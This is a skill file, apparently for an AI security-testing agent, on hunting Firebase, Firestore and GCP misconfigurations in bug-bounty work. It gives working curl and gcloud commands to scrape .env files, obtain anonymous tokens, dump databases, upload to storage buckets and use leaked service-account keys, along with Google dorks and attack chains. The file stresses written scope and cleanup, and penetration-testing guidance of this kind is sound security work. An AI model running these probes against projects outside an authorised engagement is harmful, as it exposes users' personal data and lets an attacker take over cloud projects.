---
name: hunt-firebase
description: 'Hunts Firebase / Firestore / GCP misconfiguration on web and mobile apps — the
  bug is the SECURITY RULES, not the API key (the web API key AIzaSy... is public by design).
  Covers Firebase config discovery in JS bundles / source maps / .env / APKs (firebaseConfig,
  apiKey, authDomain, firebaseio.com, firestore.googleapis.com), open Firestore security rules
  (anon-key collection enumeration and document dump via the REST API), Realtime Database read
  /write with no auth (https://<proj>.firebaseio.com/.json), anonymous-auth abuse
  (identitytoolkit accounts:signUp → idToken → data access), open email/password signUp, public
  Cloud Storage buckets (list/download/upload), enabled-provider enumeration, and leaked GCP
  service-account JSON → gcloud full project access. Use when a JS bundle/APK/.env reveals a
  Firebase API key or the target uses firebaseio.com / firestore.googleapis.com / firebaseapp.com,
  or to test Firestore/RTDB/Storage rules for public read or write. Activates for AIzaSy keys,
  firebaseConfig, firebaseio.com/.json, identitytoolkit signUp, firebasestorage, and service-account.json.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- firebase
- firestore
- realtime-database
- gcp
- cloud-misconfig
- security-rules
- anonymous-auth
- service-account
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1530
- OWASP-A05
- OWASP-A01
- CWE-284
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1530
- T1552.001
owasp:
- A05:2021-Security-Misconfiguration
- A01:2021-Broken-Access-Control
related_skills:
- hunt-supabase
- source-leak-hunt
- api-noauth-hunt
---
# Hunt: Firebase / Firestore / GCP Misconfiguration

## When to Use

Use this skill when a JS bundle, APK, source map, or `.env` reveals a Firebase API key
(`AIzaSy…`) or the target talks to `firebaseio.com`, `firestore.googleapis.com`,
`firebasestorage.googleapis.com`, or `firebaseapp.com`. Firebase SDKs **require** the API key in
the client, so the key itself is not the bug — the bug is **misconfigured Security Rules** that
leave Firestore, the Realtime Database, or Storage publicly readable or writable.

Highest-value findings:

- **Public Firestore** — anon key reads/writes every collection → full PII dump. Critical.
- **Public Realtime Database** — `https://<proj>.firebaseio.com/.json` returns all data, no auth.
  Critical.
- **Public Cloud Storage** — anonymous bucket listing, download, sometimes upload. High/Critical.
- **Open signUp** — anyone creates an auth account, then uses the JWT against Firestore. High.
- **Leaked service-account JSON** — full GCP IAM over Firestore/Storage/Functions. Critical.

**Authorization:** only test projects covered by an explicit, written engagement scope. Reads can
expose real PII and writes can corrupt production data — prefer read probes, confirm write access
with a single benign test document you then delete, and never dump or exfiltrate beyond what the
scope permits. The API key being public does not authorize you to test an out-of-scope project.

## Prerequisites

- `curl` + `python3` (or `jq`) for the REST probes and JSON parsing.
- The target's JS bundles / source maps (and APK if mobile) to recover the config.
- `gcloud` CLI only if you recover a service-account JSON.
- A throwaway email for signUp tests; a Firebase project ID (recovered from `authDomain`).

## The Proof Gate (read first — non-negotiable)

The finding is **permissive rules proven by retrieved data or a confirmed write**, not the mere
presence of a key. A public API key is expected; asserting a vuln from it alone is the classic
false positive.

**NOT confirmation:**
- Finding an `AIzaSy…` key in a bundle — public by design, Low/Info on its own.
- A `200` from a service endpoint with an empty `{}` / `{"documents":[]}` body — rules may still
  be closed; you read nothing.
- An anon `idToken` issued — token issuance ≠ data access; the rules still gate every read.

**IS confirmation:**
- Firestore/RTDB/Storage returns **real records** (PII, user docs, files) to your anon/no-auth
  request — quote distinct field values to prove it.
- A test write you control succeeds and a follow-up read shows it landed (then delete it).
- A service-account JSON authenticates with `gcloud` and lists real project resources.

**Workflow:** recover the config → probe each service unauthenticated and with an anon token →
claim the bug only when real data returns or a write is confirmed. An empty 200 or a lone key is
retracted.

## Workflow

### Step 1 — Find the Firebase project
Firebase API key format: `AIzaSy[0-9A-Za-z_-]{35}`.
```bash
# Pull the page + its JS, grep for keys and Firebase URLs
curl -sk "https://$TARGET" -o /tmp/index.html
grep -oP 'src="[^"]*\.js"' /tmp/index.html | cut -d'"' -f2 | while read js; do
  curl -sk "https://$TARGET$js" -o "/tmp/$(basename "$js")"
done
grep -rPn 'AIza[0-9A-Za-z_-]{35}' /tmp/*.js
grep -rPn 'firebaseConfig|initializeApp|authDomain|firebaseio|firestore|firebasestorage' /tmp/*.js
# Config also lives in .env / source maps
curl -sk "https://$TARGET/.env" | grep -i FIREBASE
curl -sk "https://$TARGET/.env.production" | grep -i FIREBASE
```
The project ID is the `authDomain` prefix: `<PROJECT_ID>.firebaseapp.com`.

### Step 2 — Anonymous auth (get an idToken)
```bash
API_KEY="AIzaSy..."
curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" -d '{"returnSecureToken":true}'
# Response carries idToken / localId / refreshToken if anonymous auth is enabled
ID_TOKEN="<idToken from above>"
```

### Step 3 — Firestore (read, enumerate, write)
```bash
PROJECT="your-project-id"
# Unauthenticated and anon-token reads of the document root
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents?key=$API_KEY"
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN"
# Enumerate collection ids, then a collection-group query for nested data
curl -sk -X POST "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents:listCollectionIds?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" -d '{}'
# Confirm write (CRITICAL) — then delete your test doc
curl -sk -X POST "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/zz_test?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" -H "Content-Type: application/json" \
  -d '{"fields":{"t":{"stringValue":"scope-test"}}}'
```

### Step 4 — Realtime Database
```bash
curl -sk "https://$PROJECT.firebaseio.com/.json?print=pretty"          # full dump if public
curl -sk "https://$PROJECT.firebaseio.com/.json?auth=$ID_TOKEN"
curl -sk "https://$PROJECT.firebaseio.com/users.json"
curl -sk -X PUT "https://$PROJECT.firebaseio.com/zz_test.json" -d '{"t":"scope-test"}'  # write test
curl -sk -X DELETE "https://$PROJECT.firebaseio.com/zz_test.json"      # clean up
```

### Step 5 — Cloud Storage
```bash
curl -sk "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o?key=$API_KEY"  # list
curl -sk "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o/<ENCODED_PATH>?alt=media&key=$API_KEY" -o /tmp/f
curl -sk -X POST "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o?name=zz_test.txt&key=$API_KEY" \
  -H "Content-Type: text/plain" -d "scope-test"   # upload test
```

### Step 6 — Auth surface
```bash
# Is open email/password signUp enabled?
curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"email":"throwaway@example.com","password":"Passw0rd!23","returnSecureToken":true}'
# Which providers are enabled for an identifier?
curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"identifier":"test@example.com","continueUri":"http://localhost"}'   # → allSignInMethods
```

### Step 7 — Service-account JSON → GCP
```bash
# If you recover a {"type":"service_account",...} file:
gcloud auth activate-service-account --key-file=/tmp/sa-key.json
gcloud projects get-iam-policy "$PROJECT_ID"
gcloud firestore databases list; gcloud storage buckets list; gcloud functions list
OAUTH=$(gcloud auth print-access-token)
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT_ID/databases/(default)/documents" \
  -H "Authorization: Bearer $OAUTH"
```

### Step 8 — Chain
JS key → anon auth → Firestore dump (data breach). Open signUp → JWT → write/delete collections.
Service-account JSON → full GCP (export Firestore, read Storage, invoke Functions). Document each
hop with retrieved evidence.

## Payload / Endpoint Reference

| Service | Probe | Public-rule signal |
|---------|-------|--------------------|
| Firestore REST | `GET .../documents?key=$API_KEY` (± Bearer idToken) | real `documents[]` returned |
| Firestore write | `POST .../documents/zz_test` | 200 + doc readable back |
| Realtime DB | `GET https://<proj>.firebaseio.com/.json` | full JSON tree, no auth |
| Storage list | `GET firebasestorage.../o?key=$API_KEY` | `items[]` of files |
| Anon auth | `POST identitytoolkit accounts:signUp {returnSecureToken}` | `idToken` issued |
| Open signUp | `POST accounts:signUp {email,password}` | 200 account created |
| Providers | `POST accounts:createAuthUri` | `allSignInMethods` list |
| GCP SA key | `gcloud auth activate-service-account` | resources listed |

Google dorks: `site:target.com "AIzaSy" filetype:js`, `site:target.com "firebaseConfig"`,
`site:target.com firebaseio.com`.

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a finding from a public key:

1. **What can the attacker do now?** Show retrieved real data (named PII fields, file names) or a
   confirmed write/delete — not a recovered key, not an empty 200, not a bare anon token.
2. **What does the victim lose?** Mass PII (Firestore/RTDB dump), data integrity (public write),
   files (Storage), or full project control (service-account). Grade by what actually returned: a
   key with no reachable data is Low/Info.
3. **Reproducible in 10 minutes from scratch?** One `curl` with the public key reproduces the read,
   the data is unmistakable, and a second person follows the steps to the same records.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Security Rules** | Firestore/RTDB/Storage access policy — the actual control; misconfig = the bug |
| **Public API key** | `AIzaSy…` shipped in the client by design — not a secret, not the finding alone |
| **Anonymous auth** | `accounts:signUp` with no creds issues an idToken; only useful if rules allow it |
| **Realtime Database** | `<proj>.firebaseio.com/.json` — separate API; `?print=pretty` dumps the tree |
| **Service-account JSON** | A real GCP secret (`type: service_account`) → full project access via gcloud |

## Tools & Systems

- **curl + python3/jq** — REST probes and JSON parsing for every Firebase service
- **gcloud** — only when a service-account JSON is recovered; lists/export project resources
- **JS/source-map grep** — recovers `firebaseConfig`, API key, and project ID
- **identitytoolkit endpoints** — anon auth, open signUp, and provider enumeration

## Common Pitfalls

- **Reporting the API key as the vuln.** It is public by design — the bug is the rules. Require
  retrieved data or a confirmed write.
- **Treating a 200 as access.** Empty `{"documents":[]}` means closed rules — read the body.
- **Confusing token issuance with data access.** An anon `idToken` proves nothing until a read
  returns records.
- **Destructive write tests.** Use a single throwaway document you immediately delete; never wipe
  collections to "prove" write access.
- **Wrong service path.** Firestore (`firestore.googleapis.com`) and Realtime DB
  (`<proj>.firebaseio.com/.json`) are different APIs — test both.

## Related Skills & Chains

- **hunt-supabase** — the same BaaS pattern: anon key + misconfigured row-level rules → direct
  data access; methodology mirrors this skill.
- **source-leak-hunt** — leaked `.env`/source maps are the primary source of the Firebase config
  and, critically, of service-account JSON files.
- **api-noauth-hunt** — Firestore/RTDB exposure is a BaaS instance of broken object/auth access;
  the proof discipline (real data, not 200) is shared.
- Pairs with Hannibal's JS-secret and dork tooling: dorks surface `AIzaSy` keys and
  `firebaseConfig`; this skill confirms whether the rules behind them are open.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
